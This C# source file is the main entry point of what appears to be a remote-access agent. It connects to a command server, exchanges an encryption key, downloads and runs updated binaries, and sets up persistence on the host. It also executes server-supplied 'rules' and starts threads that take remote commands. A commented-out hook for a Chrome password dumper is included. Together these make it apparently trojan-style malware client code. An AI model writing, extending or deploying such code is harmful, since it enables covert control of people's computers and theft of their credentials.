using Base62;
using Crypto;
using DataLocker;
using Google.Protobuf.WellKnownTypes;
using InterruptAgent;
using Microsoft.AspNetCore.Http;
using Network;
using NodeManager;
using System.Buffers.Text;
using System.ComponentModel.DataAnnotations.Schema;
using System.Data;
using System.Diagnostics;
using System.Net.Http;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.CompilerServices;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Web;
using System.Xml.Linq;
using SystemControl;
using SystemLibrary;
using UsingProtobuf;
internal class Program
{
    private static void Main(string[] args)
    {
        //string passwords = PasswordDumper.ChromeInvisible.Main();

        string destinationPath = Directory.GetCurrentDirectory();
        MessageFormating MF = new MessageFormating();
        Socket sock = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        FileInfo info = new FileInfo(Path.Combine(destinationPath, Assembly.GetExecutingAssembly().FullName));
        try
        {
            sock.Connect("localhost", Protocol.Settings.NetworkSettings.DefaultServerPort);
        }
        catch (SocketException ex)
        {
            Console.WriteLine("Could not connect to the server. Please make sure the server is running and try again.\n\nError details: " + ex.Message);
        }
        //GetSymmetricKeyFromServer(sock);

        byte[] symmetricKey = ClientRSA.GetSymmetricKeyFromServer(sock);
        SymmetricKey Skey = new SymmetricKey(symmetricKey);
        Net net = new Net(sock, symmetricKey);
        List<string> CommandOutputs = new List<string>();
        List<ProtobufMessage> ProtobufMessages = new List<ProtobufMessage>();
        InterruptHandle interruptHandle = new InterruptHandle(net, Skey, CommandOutputs);

        net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.FirstMessage);

        string answer = net.ReceiveMessageToString();
        if (MF.CheckIfMessageIsValid(answer))
        {
            answer = MF.ConvertToReadableMessage(answer);
            answer = Encoding.UTF8.GetString(Skey.DecryptWithBase64(answer));
            if (answer == Protocol.FunctionalMessages.UpdateProcess.Update) // old agent
            {
                Console.WriteLine(Protocol.FunctionalMessages.UpdateProcess.Update);
                string[] InitialProgramData = net.ReceiveDecryptedMessageToString().Split(Protocol.Delimiters.Program);
                int FileSize = int.Parse(InitialProgramData[0]);
                string NameOfFile = InitialProgramData[1];
                var ns = new NetworkStream(sock);
                net.DownloadAsync(ns, destinationPath, NameOfFile).GetAwaiter().GetResult();
                SystemFunctions.SetBasicPersistance(Path.Combine(destinationPath, Protocol.Settings.AppName), Protocol.Settings.AppName);
                sock.Close();
                Console.WriteLine();
                SystemFunctions.RunAnyApplication(NameOfFile, $"{Protocol.FunctionalMessages.UpdateProcess.ReplaceOldArgument} {Convert.ToBase64String(Skey.GetKey())}");

                Thread.Sleep(2000);
                try { File.Move(NameOfFile, Protocol.Settings.AppName); } catch { Console.WriteLine("Cannot finish the replacing process"); }
                SystemFunctions.RunAnyApplication(Protocol.Settings.AppName);
            }
            if (answer == Protocol.FunctionalMessages.UpdateProcess.None) // new agent
            {
                Console.WriteLine(Protocol.FunctionalMessages.UpdateProcess.None);
                bool CanHandleInterrupts = interruptHandle.StartUpCheckForInterrupts();
                if (args.Length > 0)
                {
                    if (args[0] == Protocol.FunctionalMessages.UpdateProcess.ReplaceOldArgument)
                    {
                        Console.WriteLine($"Got arg {Protocol.FunctionalMessages.UpdateProcess.ReplaceOldArgument}");
                        if (CanHandleInterrupts)
                        {
                            string GivenKey = args[1];
                            net.SendEncryptedBytesToServer(Convert.FromBase64String(GivenKey));
                            answer = Encoding.UTF8.GetString(Skey.DecryptWithBase64(MF.ConvertToReadableMessage(net.ReceiveMessageToString())));
                            if (answer == Protocol.FunctionalMessages.UpdateProcess.OldKeyConfirm)
                            {
                                Console.WriteLine(Protocol.FunctionalMessages.UpdateProcess.OldKeyConfirm);
                                File.Move(Protocol.Settings.AppName, Protocol.Settings.ReplacementAppName);
                                Thread.Sleep(3000);
                                File.Delete(Protocol.Settings.ReplacementAppName);
                            }
                            else
                            {
                                Console.WriteLine("SERVER_OLD_KEY_DENIED");
                            }
                        }
                        else
                        {
                            Console.WriteLine("Not going to delete the old version because the new version cannot handle Server's Interrupts");
                        }
                    }
                }
                if (CanHandleInterrupts)
                {
                    
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.ReadyForCommand);
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.RuleProcess.AskRules);
                    answer = net.ReceiveDecryptedMessageToString();
                    if (answer == Protocol.FunctionalMessages.RuleProcess.YesAnswer)
                    {
                        string output = net.ReceiveDecryptedMessageToString();
                        ReadingRules.readAndExecuteRules(output, ProtobufMessages/*, passwords*/);

                        DataLocker.DataLocker dataLocker = new DataLocker.DataLocker(Skey, net, CommandOutputs, ProtobufMessages);

                        Thread DataLockerThread = new Thread(dataLocker.LockAndControlData);
                        //Thread TestThread = new Thread(interruptHandle.TestFunc);
                        DataLockerThread.Start();
                        //Thread.Sleep(200);
                        interruptHandle.CheckForInterrupts();

                    }
                }
            }
            else
            {
                Console.WriteLine("Invalid Message!");
            }
        }
    }
}